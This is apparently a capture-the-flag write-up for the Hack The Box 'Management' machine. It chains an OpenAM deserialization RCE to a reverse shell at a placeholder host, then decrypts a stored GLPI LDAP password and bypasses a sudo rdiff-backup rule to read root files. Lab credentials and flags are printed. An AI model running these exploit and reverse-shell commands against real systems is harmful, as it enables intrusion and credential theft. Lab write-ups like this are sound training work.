# HTB Management — Full Writeup

Target: 10.129.244.176
Hostname: management.htb
OS: Ubuntu Linux

The foothold comes from pre-authentication RCE in OpenAM. I then used GLPI’s database credentials to retrieve an encrypted LDAP password, pivoted to owen, and abused the rdiff-backup sudo rule to read the root flag.

## 1. Reconnaissance

I scanned the target’s TCP ports:

nmap -Pn -sT -sC -sV -p- --min-rate 1500 10.129.244.176

The externally reachable services were:

| Port | Service |
|---|---|
| 22 | OpenSSH |
| 80 | nginx; redirects to HTTPS |
| 443 | nginx; HTTPS |

The TLS certificate identified management.htb and its wildcard subdomains. I added the main site and SSO host to my local hosts file:

echo '10.129.244.176 management.htb sso.management.htb' | sudo tee -a /etc/hosts

The main site is a static landing page. Its client-side app links to sso.management.htb, which redirects to the OpenAM login page at /openam/.

## 2. Initial foothold: OpenAM RCE

OpenAM exposes password-reset JATO endpoints. The endpoint /openam/ui/PWResetUserValidation was reachable without authentication and returned HTTP 200. The target’s installed version was OpenAM 16.0.5, which is affected by CVE-2026-33439 (https://github.com/OpenIdentityPlatform/OpenAM/security/advisories/GHSA-2cqq-rpvq-g5qj): unsafe deserialization of the jato.clientSession parameter in JATO endpoints. I used the public CVE-2026-33439 PoC (https://github.com/TheMalwareGuardian/CVE-2026-33439).

The exploit requires JDK 21 to build its payload:

sudo apt install openjdk-21-jdk-headless
git clone https://github.com/TheMalwareGuardian/CVE-2026-33439

In one terminal, I started a listener:

nc -lvnp 4444

Then I ran the exploit, replacing ATTACKER_IP with my HTB VPN address:

cd CVE-2026-33439/"02 Exploit"

python3 Exploit_CVE_2026_33439.py \
  --url https://sso.management.htb/openam \
  --jars Jars/ \
  --endpoint /ui/PWResetUserValidation \
  --command 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'

The callback provided a shell as the low-privileged openam service account. I confirmed the account with:

id

## 3. Pivot from openam to owen

GLPI was installed at /opt/glpi. Its database configuration was readable by openam:

cat /opt/glpi/config/config_db.php

It contained the MariaDB credentials:

Database: glpidb
User:     glpi
Password: 8rhu0L6Pw4Y7

I queried GLPI’s LDAP configuration:

mariadb -h127.0.0.1 -uglpi -p'8rhu0L6Pw4Y7' glpidb -N \
  -e 'SELECT name,rootdn,rootdn_passwd FROM glpi_authldaps;'

The result included an encrypted service-account password:

cn=svc-glpi,ou=services,dc=management,dc=htb
avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==

GLPI stores the encryption key in /opt/glpi/config/glpicrypt.key. From /opt/glpi, I used GLPI’s own GLPIKey class to decrypt the value:

cd /opt/glpi

php -r 'define("GLPI_CONFIG_DIR","/opt/glpi/config");
require "vendor/autoload.php";
echo (new \GLPIKey())->decrypt("avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==")."\n";'

The decrypted password was:

WpczC40GhTbk

That password worked for the local owen account:

su - owen

I read the user flag:

cat ~/user.txt

User flag:

5fb300fde1885a40e570289a9259e82a

## 4. Root flag through rdiff-backup

As owen, I checked the available sudo command:

sudo -l

The rule allowed a read-only rdiff-backup server restricted to /opt/backup, but its wildcard accepted additional arguments:

(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *

I supplied a custom remote schema with an additional --restrict-path argument and requested /root as the source:

rdiff-backup \
  --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s' \
  /root::/root \
  /tmp/rbackup

The backup completed. I read the root flag from the retrieved copy:

cat /tmp/rbackup/root.txt

Root flag:

74a6dfe462161bc73e21569b9c75ee4d

## Attack chain

management.htb landing page
  → sso.management.htb
  → OpenAM 16.0.5 pre-auth RCE via jato.clientSession
  → shell as openam
  → GLPI DB credentials and encrypted LDAP password
  → decrypt with glpicrypt.key
  → su to owen
  → rdiff-backup sudo restriction bypass
  → read /root/root.txt
